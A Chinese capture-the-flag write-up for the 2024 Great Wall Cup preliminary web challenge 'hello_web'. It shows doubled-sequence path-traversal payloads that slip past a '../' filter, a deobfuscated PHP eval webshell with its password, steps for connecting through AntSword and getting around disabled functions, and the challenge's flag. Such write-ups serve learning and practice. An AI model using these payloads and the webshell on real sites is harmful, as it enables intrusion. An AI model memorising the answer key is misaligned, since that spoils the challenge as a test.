---
赛事: 第二届“长城杯”（2024，暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 初赛
题目: hello_web
方向: Web
来源: https://cloud.tencent.com/developer/article/2477739 ; https://hcnote.cn/2024/12/25/12056.html ; https://cn-sec.com/archives/3525853.html
抓取时间: 2026-12-13
完整度: 完整
---

# hello_web（Web · 长城杯 2024 初赛）

## 题面

> 网站的秘密，快来发现他

解出 501 队，分值 50。无附件，纯线上环境。

## 分析

1. 首页给出一段 base64，解出来是假 flag，说明只是引导。
2. 页面源码里提示两个文件：`../hackme.php`、`../tips.php`。入口形如 `index.php?file=`。
3. `?file=../hackme.php` 被过滤（`../` 被吃掉或拒绝）。用双写绕过，两种等价写法：
   - `?file=..././hackme.php`（幻城云笔记）
   - `?file=....//hackme.php`（腾讯云）

   过滤只删一次 `../`，剩下的拼回去仍是 `../`。
4. `tips.php` 是 `phpinfo()`，可以确认大量危险函数被 `disable_functions` 禁用，也能看到 open_basedir 等限制。
5. `hackme.php` 是一个被混淆的一句话木马：两层 base64 + 一张 urldecode 字符表拼出 `base64_decode`。本地起 php 逐层 `echo` 即可还原，得到形如：

   ```php
   <?php @eval($_POST['cmd_66.99']); ?>
   ```

   密码里有 `.` 这类非法变量名字符，蚁剑/菜刀里改用中括号写法：`cmd[66.99`。
6. 蚁剑连接：

   ```
   http://TARGET/index.php?file=....//hackme.php
   ```

   密码 `cmd[66.99`。
7. 连上后命令执行与文件管理被禁用。挂蚁剑的 UserFilter（php7 绕过插件）后重新连接，再 `find / -name flag -type f` 定位 flag 文件并读取。

幻城云笔记的对应实例地址（原文记录，供比对）：

```
http://eci-2zed8l51f9k8f9ptch3w.cloudeci1.ichunqiu.com/index.php?file=..././hackme.php
http://eci-2zef3sej7rworr0h35d8.cloudeci1.ichunqiu.com/index.php?file=....//hackme.php
```

## 结果

- 腾讯云 WP 记录 flag 位于 `/var/run/log/13c448004444d2791e0661fa2f216b20/flag`，内容：

  ```
  flag{7cc8ccc6-fcaf-4446-9f38-e1de21c0da97}
  ```

- 幻城云笔记只写到 `find / -name flag -type f` 后读到 flag，未给明文。

## 复现脚本

见 `solve.py`：还原混淆马 + 拼装请求 + 批量试探双写变体。

## 来源

- <https://cloud.tencent.com/developer/article/2477739>（第二届“长城杯”铁人三项赛(防护赛)初赛WriteUP）
- <https://hcnote.cn/2024/12/25/12056.html>（幻城云笔记，幻城科技队）
- <https://cn-sec.com/archives/3525853.html>（第二届长城杯&CISCN 部分WP，`..././tips.php` 双写）
